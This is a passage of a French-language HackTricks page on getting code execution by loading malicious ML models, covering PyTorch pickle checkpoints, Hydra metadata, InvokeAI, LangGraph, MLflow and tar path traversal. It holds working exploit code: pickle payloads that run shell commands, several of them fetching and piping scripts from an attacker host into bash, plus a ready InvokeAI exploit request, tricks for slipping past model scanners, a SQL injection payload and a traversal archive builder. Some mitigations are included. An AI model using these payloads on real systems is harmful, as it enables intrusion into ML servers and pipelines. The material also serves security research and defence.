# <span class="translation-source-anchor" id="models-rce"></span>RCE des modèles

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Chargement de modèles pour RCE

Les modèles d’apprentissage automatique sont généralement partagés dans différents formats, tels que ONNX, TensorFlow, PyTorch, etc. Ces modèles peuvent être chargés sur les machines des développeurs ou dans des systèmes de production pour être utilisés. En général, les modèles ne devraient pas contenir de code malveillant, mais dans certains cas, ils peuvent servir à exécuter du code arbitraire sur le système, soit comme fonctionnalité prévue, soit en raison d’une vulnérabilité dans la bibliothèque de chargement des modèles.

Le tableau suivant présente des vulnérabilités représentatives de cette catégorie :

| **Framework / outil**        | **Vulnérabilité (CVE, le cas échéant)**                                                    | **Vecteur RCE**                                                                                                                           | **Références**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Désérialisation non sécurisée dans* `torch.load` **(CVE-2025-32434)**                                                              | Un fichier pickle malveillant dans un point de contrôle de modèle entraîne l’exécution de code (contournement de la protection `weights_only`)                                        | |
| **TorchServe** de PyTorch      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | Une SSRF et le téléchargement d’un modèle malveillant entraînent l’exécution de code ; la désérialisation Java permet une RCE dans l’API de gestion.                                        | |
| **NVIDIA Merlin Transformers4Rec** | Désérialisation non sécurisée d’un point de contrôle via `torch.load` **(CVE-2025-23298)**                                           | Un point de contrôle non fiable déclenche un réducteur pickle lors de l’appel à `load_model_trainer_states_from_checkpoint` → exécution de code dans le processus de travail ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (gestionnaires de points de contrôle SQLite/Redis) | Injection SQL et hook d’extension MessagePack non sécurisé **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | La clé `filter` contrôlée par l’utilisateur injecte une syntaxe SQL/JSON-path, `UNION SELECT` fabrique une fausse ligne de point de contrôle, puis la désérialisation `msgpack` importe et appelle du code Python choisi par l’attaquant | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML non sécurisé) <br> **CVE-2024-3660** (Lambda de Keras)                                                      | Le chargement d’un modèle depuis un fichier YAML utilise `yaml.unsafe_load` (exécution de code) <br> Le chargement d’un modèle avec une couche **Lambda** exécute du code Python arbitraire          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (analyse syntaxique TFLite)                                                                                          | Un modèle `.tflite` conçu à cet effet provoque un dépassement d’entier → corruption du tas (exécution de code à distance potentielle)                                                      | |
| **Scikit-learn** (Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Le chargement d’un modèle via `joblib.load` exécute le pickle contenant la charge utile `__reduce__` de l’attaquant                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` non sécurisé) *controversé*                                                                              | Par défaut, `numpy.load` autorisait les tableaux d’objets sérialisés avec pickle – un fichier `.npy/.npz` malveillant déclenche l’exécution de code                                            | |
| **ONNX / ONNX Runtime**     | **CVE-2022-25882** (traversée de répertoires) <br> **CVE-2024-5187** (traversée de répertoires dans les archives tar)                                                    | Le chemin des poids externes du modèle ONNX peut sortir du répertoire (lecture de fichiers arbitraires) <br> Une archive tar contenant un modèle ONNX malveillant peut écraser des fichiers arbitraires (et permettre l’exécution de code à distance) | |
| ONNX Runtime (risque de conception)  | *(Aucun CVE)* opérateurs personnalisés ONNX / flux de contrôle                                                                                    | Un modèle utilisant un opérateur personnalisé nécessite le chargement du code natif de l’attaquant ; des graphes de modèles complexes détournent la logique pour exécuter des calculs non prévus   | |
| **NVIDIA Triton Server**    | **CVE-2023-31036** (traversée de répertoires)                                                                                          | L’utilisation de l’API de chargement de modèle avec `--model-control` activé permet une traversée de chemin relative pour écrire des fichiers (par exemple, écraser `.bashrc` afin d’obtenir une exécution de code à distance)    | |
| **GGML (format GGUF)**      | **CVE-2024-25664 … 25668** (plusieurs débordements du tas)                                                                         | Un fichier de modèle GGUF mal formé provoque des débordements de tampon dans le tas lors de l’analyse, permettant l’exécution de code arbitraire sur le système de la victime                     | |
| **Keras (anciens formats)**   | *(Aucun nouveau CVE)* Modèle Keras H5 hérité                                                                                         | Un modèle HDF5 (`.h5`) malveillant contenant du code dans une couche Lambda s’exécute toujours au chargement (le mode safe_mode de Keras ne couvre pas l’ancien format – « attaque par rétrogradation ») | |
| **Autres** (généralités)        | *Défaut de conception* – Sérialisation Pickle                                                                                         | De nombreux outils de ML (par exemple, les formats de modèles basés sur pickle et `pickle.load` en Python) exécutent du code arbitraire intégré aux fichiers de modèle, sauf si des mesures d’atténuation sont prises. | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Métadonnées non fiables transmises à `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Les métadonnées/configurations de modèle contrôlées par un attaquant définissent `_target_` comme un appelable arbitraire (par ex. `builtins.exec`) → exécuté au chargement, même avec des formats « sûrs » (`.safetensors`, `.nemo`, `config.json` du dépôt) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

De plus, il existe des modèles basés sur pickle en Python, comme ceux utilisés par [PyTorch](https://github.com/pytorch/pytorch/security), qui peuvent servir à exécuter du code arbitraire sur le système s’ils ne sont pas chargés avec `weights_only=True`. Ainsi, tout modèle basé sur pickle peut être particulièrement vulnérable à ce type d’attaque, même s’il ne figure pas dans le tableau ci-dessus.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Contourner les vérifications statiques sur les points de contrôle basés sur pickle

Un chemin de chargement de modèle qui appelle sans restriction `pickle.load()`, `joblib.load()` ou `torch.load(..., weights_only=False)` constitue un point d’exécution, et non un simple analyseur.<sup>[[22]](#references)</sup> Dans PyTorch 2.6, `torch.load()` utilise par défaut `weights_only=True` lorsqu’aucun module pickle personnalisé n’est fourni ; les exemples ci-dessous nécessitent un chargeur sans restriction ou une application qui désactive cette protection pour charger un objet non pris en charge.<sup>[[4]](#references)</sup> Un résultat d’analyse statique propre ne change rien à cette limite.<sup>[[21]](#references)</sup>

Consultez [la désérialisation pickle en Python](../pentesting-web/deserialization/#pickle) pour connaître le principe de base `__reduce__` et [la liste d’autorisations d’importation ML de Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) pour les vérifications d’importation à l’exécution.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Enregistrer un appelable, puis le résoudre avec `EXT2`

Un pickle peut appeler `copyreg.add_extension` via `REDUCE`, afin d’enregistrer une paire module/nom sous un code d’extension numérique choisi par l’attaquant. Un `EXT2` ultérieur résout ce code en l’appelable, qu’un autre `REDUCE` peut invoquer. L’appelable critique n’est donc pas l’opérande d’un opcode `GLOBAL` ou `STACK_GLOBAL`. Binarly a démontré ce mécanisme avec `multiprocessing.util.spawnv_passfds` ; quatre des cinq analyseurs évalués ne l’ont pas détecté, tandis que SaferPickle l’a repéré. La modification du registre et la résolution `EXT2` ont lieu au cours de la même opération de désérialisation.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Il s’agit d’une ébauche d’opcodes, et non d’un point de contrôle complet : le chargeur externe doit accepter le flux pickle qui l’enveloppe. Un analyseur qui ne recherche les fonctions appelables dangereuses que dans les opérandes `GLOBAL` manque la recherche ultérieure ; un analyseur sans prise en charge de `EXT2` peut échouer avant de produire un verdict. Une liste d’autorisations stricte pourrait tout de même rejeter `copyreg.add_extension` lui-même.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Dissimuler les types d’objets code construits derrière des fonctions ordinaires

Une autre chaîne de pickle peut obtenir `FunctionType` à partir de `type(copy.copy)` et `CodeType` à partir de `type(copy.copy.__code__)`, puis construire un objet code à partir du bytecode fourni, l’envelopper dans une fonction et l’appeler. La variante publiée obtient `__code__` au moyen de `operator.methodcaller('__getattribute__', '__code__')`, de sorte que le pickle n’a pas besoin d’importer l’un ou l’autre des constructeurs par son nom. La disposition des champs de `CodeType(...)` et le bytecode dépendent de la version de CPython ; une charge utile conçue pour un autre interpréteur peut échouer avant l’exécution. SaferPickle a tout de même signalé l’exemple présenté, mais l’a rétrogradé au statut `suspicious` ; les quatre autres analyseurs évalués ne l’ont pas détecté.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Déclencher un deuxième chargement de modèle à partir d’un argument de pickle

Un pickle externe peut appeler `torch.storage._load_from_bytes` en lui fournissant comme argument un modèle sérialisé contrôlé par un attaquant. Cette fonction appelle `torch.load(io.BytesIO(b), weights_only=False)` ; le modèle imbriqué est donc désérialisé sans restriction liée à weights_only, même si, pour un analyseur de codes opérationnels de premier niveau, il ne s’agit que d’octets transmis à une fonction appelable. Le chargement externe doit tout de même autoriser cette fonction appelable ; `weights_only=True` ne suffit pas à lui seul pour que le pickle externe l’accepte. Les analyseurs qui ne parcourent pas récursivement les octets imbriqués peuvent manquer la chaîne interne `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Résoudre un nom de module de pickle ancien au moment du chargement

Pour les protocoles de pickle antérieurs à 3, `fix_imports=True`, valeur par défaut de Python, associe une référence `GLOBAL` à `commands.run` à `subprocess.run` par l’intermédiaire de `_compat_pickle.IMPORT_MAPPING`. Un analyseur qui compare la chaîne littérale du module à une liste de refus contenant `subprocess` peut donc ne pas détecter la fonction appelable à l’exécution. Cela nécessite un chargeur qui conserve le mappage de compatibilité et accepte les arguments d’appel qui en résultent.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Faire passer un point de contrôle qui n’est pas un ZIP devant un analyseur limité aux ZIP

La sélection du format peut échouer indépendamment de l’inspection des codes opérationnels : Binarly a constaté que ModelScan 0.8.8 dirigeait les fichiers `.bin`, `.pt`, `.pth` et `.ckpt` vers un analyseur PyTorch spécialisé dans les ZIP, et ignorait un flux pickle qui n’est pas un ZIP au lieu de le confier à son analyseur de pickle classique. L’étude a également décrit une ancienne disposition de modèle TAR que `torch.load()` accepte, mais que ModelScan et JFrog n’inspectaient pas. Il s’agit de lacunes propres à certaines versions d’analyseurs, et non de caractéristiques de tous les analyseurs de modèles.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Exécuter du code avant qu’un analyseur statique n’atteigne une fin malformée

Un analyseur qui parcourt entièrement un pickle avec `pickletools.genops()` peut lever une exception sur un code opérationnel tronqué après un `REDUCE` valide. Le désérialiseur sans restriction a déjà appelé la fonction avant de rencontrer cette fin, même si le chargement complet lève ensuite une exception. Dans l’exemple rapporté, un `BINUNICODE` tronqué était placé juste après le `REDUCE` exécuté, ce qui faisait échouer `pickletools.genops()` alors que l’effet secondaire d’écriture du fichier s’était déjà produit. Cela ne contourne un scanner que si celui-ci considère l’erreur d’analyse comme bénigne ou ignore le fichier. Cette méthode n’est utile que si l’effet secondaire importe même sans modèle renvoyé avec succès ; une cible qui exige un chargement complet peut rejeter l’artefact.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Métadonnées Hydra → exécution de code à distance (fonctionne même avec safetensors)

`hydra.utils.instantiate()` importe et appelle n’importe quel `_target_` qualifié par un chemin de points dans un objet de configuration ou de métadonnées. Lorsque des bibliothèques telles que Hugging Face Transformers transmettent des **métadonnées de modèle non fiables** à `instantiate()`, un attaquant peut fournir un appelable et des arguments qui s’exécutent immédiatement pendant le chargement du modèle (sans pickle requis).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Exemple de charge utile (fonctionne dans `.nemo` de `model_config.yaml`, dans le `config.json` d’un dépôt ou dans `__metadata__` à l’intérieur d’un fichier `.safetensors`) :

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Points clés :
- Déclenché avant l’initialisation du modèle dans `restore_from/from_pretrained` de NeMo, les codeurs Hugging Face d’uni2TS et les chargeurs FlexTok.
- La liste de blocage des chaînes de caractères d’Hydra peut être contournée via des chemins d’importation alternatifs (par ex. `enum.bltns.eval`) ou des noms résolus par l’application (par ex. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok analyse également les métadonnées converties en chaînes à l’aide de `ast.literal_eval`, ce qui permet un déni de service (surcharge du processeur et de la mémoire) avant l’appel à Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 Exécution de code à distance dans InvokeAI via `torch.load` (CVE-2024-12029)

`InvokeAI` est une interface Web libre populaire pour Stable Diffusion. Les versions **5.3.1 – 5.4.2** exposent le point de terminaison REST `/api/v2/models/install`, qui permet aux utilisateurs de télécharger et de charger des modèles depuis des URL arbitraires.<sup>[[1]](#references)</sup>

En interne, le point de terminaison finit par appeler :

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Lorsque le fichier fourni est un **checkpoint PyTorch (`*.ckpt`)**, `torch.load` effectue une **désérialisation pickle**.  Comme le contenu provient directement de l’URL contrôlée par l’utilisateur, un attaquant peut intégrer un objet malveillant doté d’une méthode personnalisée `__reduce__` dans le checkpoint ; cette méthode est exécutée **pendant la désérialisation**, ce qui entraîne une **exécution de code à distance** sur le serveur InvokeAI.

La vulnérabilité a reçu l’identifiant **CVE-2024-12029** (CVSS 9,8, EPSS 61,17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Guide d’exploitation étape par étape

1. Créer un checkpoint malveillant :

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Hébergez `payload.ckpt` sur un serveur HTTP que vous contrôlez (par ex. `http://ATTACKER/payload.ckpt`).
3. Déclenchez le point de terminaison vulnérable (aucune authentification requise) :

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Lorsque InvokeAI télécharge le fichier, il appelle `torch.load()` → le gadget `os.system` s’exécute et l’attaquant obtient la possibilité d’exécuter du code dans le contexte du processus InvokeAI.

Exploit prêt à l’emploi : le module **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` automatise l’ensemble du processus.<sup>[[3]](#references)</sup>

#### Conditions

• InvokeAI 5.3.1-5.4.2 (indicateur d’analyse désactivé par défaut **false**)
• `/api/v2/models/install` accessible à l’attaquant
• Le processus dispose des permissions nécessaires pour exécuter des commandes shell

#### <span class="translation-source-anchor" id="mitigations"></span>Mesures d’atténuation

* Mettez à niveau vers **InvokeAI ≥ 5.4.3** : le correctif définit `scan=True` par défaut et effectue une analyse antimalware avant la désérialisation.<sup>[[2]](#references)</sup>
* Pour les dictionnaires d’état de tenseurs, utilisez l’API documentée `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Cela limite la désérialisation avec pickle, mais n’empêche pas les attaques par déni de service.<sup>[[4]](#references)</sup>
* Imposez des listes d’autorisation et des signatures pour les sources des modèles, et exécutez le service avec le minimum de privilèges.

> ⚠️ N’oubliez pas que **tout** format basé sur Python pickle (y compris de nombreux fichiers `.pt`, `.pkl`, `.ckpt`, `.pth`) est intrinsèquement dangereux à désérialiser depuis des sources non fiables.

---

Pour les anciennes versions d’InvokeAI derrière un proxy inverse, ajoutez ces règles à l’emplacement proxy existant pour l’installation des modèles. Nginx s’arrête à la première règle correspondante : la liste d’autorisation CI doit donc précéder `deny all` ; les inverser bloque également les clients CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 Exécution de code à distance (RCE) dans NVIDIA Merlin Transformers4Rec via `torch.load` non sécurisé (CVE-2025-23298)

Transformers4Rec de NVIDIA (qui fait partie de Merlin) exposait un chargeur de points de contrôle non sécurisé qui appelait directement `torch.load()` sur des chemins fournis par l’utilisateur. Comme `torch.load` s’appuie sur Python `pickle`, un point de contrôle contrôlé par un attaquant peut exécuter du code arbitraire via un réducteur pendant la désérialisation.<sup>[[5]](#references)</sup>

Chemin vulnérable (avant le correctif) : `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Pourquoi cela entraîne une RCE : dans Python pickle, un objet peut définir un réducteur (`__reduce__`/`__setstate__`) qui renvoie un appelable et des arguments. L’appelable est exécuté pendant la désérialisation avec pickle. Si un tel objet se trouve dans un point de contrôle, il s’exécute avant que les poids ne soient utilisés.

Exemple minimal de point de contrôle malveillant :

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Vecteurs de diffusion et ampleur des dégâts :
- Points de contrôle/modèles piégés partagés via des dépôts, des compartiments ou des registres d’artefacts
- Pipelines automatisés de reprise/déploiement qui chargent automatiquement les points de contrôle
- L’exécution a lieu au sein des processus de travail d’entraînement/d’inférence, souvent avec des privilèges élevés (p. ex. en tant que root dans des conteneurs)

Correctif : le commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) a remplacé l’appel direct à `torch.load()` par un désérialiseur restreint, fondé sur une liste d’autorisation et implémenté dans `transformers4rec/utils/serialization.py`. Le nouveau chargeur valide les types et les champs, et empêche l’appel de fonctions arbitraires pendant le chargement.<sup>[[7]](#references)</sup>

Recommandations de sécurité spécifiques aux points de contrôle PyTorch :
- Ne désérialisez pas avec pickle des données non fiables. Privilégiez les formats non exécutables comme [Safetensors](https://huggingface.co/docs/safetensors/index) ou ONNX lorsque c’est possible.
- Si vous devez utiliser la sérialisation PyTorch, assurez-vous que `weights_only=True` est activé (fonctionnalité prise en charge dans les versions récentes de PyTorch) ou utilisez un désérialiseur personnalisé fondé sur une liste d’autorisation, similaire au correctif de Transformers4Rec.<sup>[[4]](#references)</sup>
- Vérifiez la provenance et les signatures des modèles, et mettez la désérialisation en bac à sable (seccomp/AppArmor ; utilisateur non-root ; système de fichiers à accès restreint et aucune sortie réseau).
- Surveillez les processus enfants inattendus lancés par les services de ML lors du chargement des points de contrôle ; tracez l’utilisation de `torch.load()`/`pickle`.

POC et références sur la vulnérabilité/le correctif :<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Chargeur vulnérable avant correctif : https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC de point de contrôle malveillant : https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Chargeur après correctif : https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Exemple – créer un modèle PyTorch malveillant

- Créer le modèle :

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Charger le modèle :

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Désérialisation dans Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

FaceDetection-DSFD de Tencent expose un point de terminaison `resnet` qui désérialise des données contrôlées par l’utilisateur. ZDI a confirmé qu’un attaquant distant peut amener une victime à charger une page ou un fichier malveillant, lui faire envoyer un objet binaire sérialisé spécialement conçu à ce point de terminaison et déclencher la désérialisation en tant que `root`, ce qui entraîne une compromission totale.

Le déroulement de l’exploitation ressemble aux attaques classiques par pickle :

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Tout gadget accessible pendant la désérialisation (constructeurs, `__setstate__`, rappels du framework, etc.) peut être utilisé de la même manière, que le transport soit HTTP, WebSocket ou un fichier déposé dans un répertoire surveillé.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>Injection SQL dans le checkpointer LangGraph → exécution de code à distance via MessagePack

Cette chaîne d’attaque est intéressante, car l’attaquant **n’a pas besoin de téléverser un fichier de modèle malveillant**. À la place, l’application expose une **API de persistance d’agent IA** (`get_state_history(..., filter=...)`) et les entrées utilisateur parviennent au générateur de requêtes du checkpointer.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Injection SQL structurelle dans les filtres de métadonnées

Une construction SQLite vulnérable ressemblait à ceci :

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

La valeur est liée plus tard, mais `query_key` est concaténé dans la **chaîne du chemin JSON** ; un `'` dans la clé du dictionnaire sort donc de `'$.{query_key}'` et injecte du SQL. La même leçon s’applique aux **chemins JSON, identifiants, opérateurs, `LIMIT` et champs TTL** : les espaces réservés ne protègent que les valeurs, pas la syntaxe structurelle des requêtes.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` peut viser des points d’exploitation en aval, pas seulement le vol de données

La requête renvoie `type` et les octets `checkpoint` sérialisés, qui sont ensuite utilisés comme suit :

```python
self.serde.loads_typed((type, checkpoint))
```

Cela signifie qu’une injection SQL dans la clause `WHERE` peut injecter une **fausse ligne de résultat** :

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Si le code en aval analyse, désérialise, écrit ou exécute une colonne sélectionnée, associez cette colonne au point d’exploitation correspondant. Dans ce cas, la fausse ligne transforme l’injection SQL en **désérialisation contrôlée par l’attaquant**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Les hooks d’extension MessagePack non sécurisés équivalent à des gadgets de code

Le chemin `msgpack` de LangGraph utilisait un hook d’extension personnalisé qui dépaquetait un tuple imbriqué et exécutait :

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Ainsi, un objet d’extension MessagePack encodant l’équivalent de `("os", "system", "id > /tmp/pwned")` importe `os`, résout `system` et exécute la commande. Lors de l’audit de frameworks d’IA, examinez les **fonctions de réhydratation personnalisées MessagePack/JSON/pickle** afin de repérer les importations dynamiques, la réflexion ou la répartition arbitraire vers des fonctions appelables.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Modèle pratique d’audit des frameworks d’agents

Examinez toute entrée contrôlée par l’utilisateur qui atteint :
- les API d’historique d’état, de mémoire, de relecture ou de liste des points de contrôle
- les générateurs de filtres structurés qui produisent des fragments de requêtes SQL ou Redis
- les désérialiseurs personnalisés (`pickle`, `msgpack`, hooks d’objet `json`, constructeurs YAML)
- les chemins de récupération qui font confiance aux lignes renvoyées par la couche de persistance

Cette chaîne spécifique a affecté les déploiements LangGraph autohébergés utilisant des points de contrôle **SQLite** ou **Redis** , lorsque des utilisateurs non fiables pouvaient contrôler `filter`. Les versions corrigées mentionnées dans la divulgation étaient `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` et `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Écrasement d’un artefact MLflow PyFunc entraînant une exécution de code à distance via pickle

Un MLflow PyFunc créé à partir d’un `PythonModel` peut enregistrer l’objet sérialisé sous le nom `python_model.pkl`. Les métadonnées du modèle désignent `mlflow.pyfunc.model` comme chargeur, et l’implémentation de MLflow utilise ce nom de fichier pour le modèle Python enregistré. Par conséquent, un accès en écriture au magasin d’artefacts peut permettre l’exécution de code dans une autre application qui chargera ultérieurement le modèle.<sup>[[17]](#references)[[18]](#references)</sup>

La chaîne d’exploitation utile est **autorisation d’écrire des artefacts → remplacer le pickle → faire recharger le modèle par un consommateur d’inférence**. Pour une expérience utilisant une racine `mlflow-artifacts:/...` avec proxy, recensez le chemin des artefacts de l’expérience, de l’exécution et du modèle. Le serveur de suivi expose `GET` et `PUT` sur `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Un réducteur minimal peut exécuter une commande dès que le consommateur désérialise l’artefact avec pickle. Générer la charge utile avec la version de Python indiquée dans `MLmodel` évite les problèmes de compatibilité.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Déclenchez l’opération qui **charge le modèle existant**, par exemple une prédiction, une évaluation ou un déploiement. Ne commencez pas par réentraîner le modèle, car l’entraînement peut remplacer l’artefact malveillant par un nouveau modèle. Une erreur de l’application ne réfute pas l’exploitation : le réducteur renvoie le code de sortie entier de la commande au lieu d’un modèle utilisable. Commencez par un effet secondaire observable, comme un rappel ICMP ou HTTP, puis remplacez-le par la charge utile finale.<sup>[[20]](#references)</sup>

Lors de l’évaluation, distinguez l’autorisation de créer une exécution de celle d’écraser les artefacts appartenant à une autre exécution. Examinez l’authentification et les autorisations de mise à jour par exécution, repérez les modifications inattendues de `python_model.pkl` et considérez la provenance et l’intégrité du modèle comme faisant partie de la frontière d’exécution. Le code MLflow actuel permet également de définir `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` et recommande d’utiliser des artefacts « models-from-code » plutôt que de charger des données cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Serveurs de modèles exposés et infrastructure ML

Le chargement d’un modèle malveillant n’est pas le seul moyen d’exécuter du code sur une infrastructure ML. Les API de soumission de tâches, les points de terminaison de validation de code et les extractions depuis un registre de modèles des services d’IA autohébergés peuvent permettre l’exécution de code sans aucun fichier de modèle. Voir [Services d’IA autohébergés exposés](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Des modèles au path traversal

Comme indiqué dans [**cet article de blog**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), la plupart des formats de modèles utilisés par différents frameworks d’IA sont basés sur des archives, généralement des fichiers `.zip`. Il pourrait donc être possible d’exploiter ces formats pour effectuer des attaques par traversée de chemin, permettant de lire des fichiers arbitraires sur le système où le modèle est chargé.<sup>[[16]](#references)</sup>

Par exemple, le code suivant permet de créer un modèle qui crée un fichier dans le répertoire `/tmp` lors de son chargement :

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ou encore, le code suivant permet de créer un modèle qui crée un lien symbolique vers le répertoire `/tmp` lors de son chargement :

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
